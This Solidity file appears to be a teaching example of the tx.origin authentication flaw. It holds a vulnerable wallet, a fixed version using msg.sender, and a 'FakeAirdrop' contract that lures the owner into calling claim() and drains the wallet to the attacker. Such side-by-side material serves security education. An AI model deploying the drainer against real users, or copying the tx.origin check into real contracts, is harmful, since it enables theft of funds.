// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice VULNERABLE: tx.origin is the outermost signer, not the caller.
contract OriginWallet {
    address public immutable owner = msg.sender;

    receive() external payable {}

    function send(address payable to, uint256 amount) external {
        require(tx.origin == owner, "not owner");
        to.transfer(amount);
    }
}

/// @notice Fixed: authenticates the immediate caller.
contract SenderWallet {
    address public immutable owner = msg.sender;

    receive() external payable {}

    function send(address payable to, uint256 amount) external {
        require(msg.sender == owner, "not owner");
        to.transfer(amount);
    }
}

/// @notice Looks harmless to the owner who calls claim(), then drains their wallet.
contract FakeAirdrop {
    address payable immutable thief = payable(msg.sender);

    function claim(OriginWallet victim) external {
        victim.send(thief, address(victim).balance);
    }
}
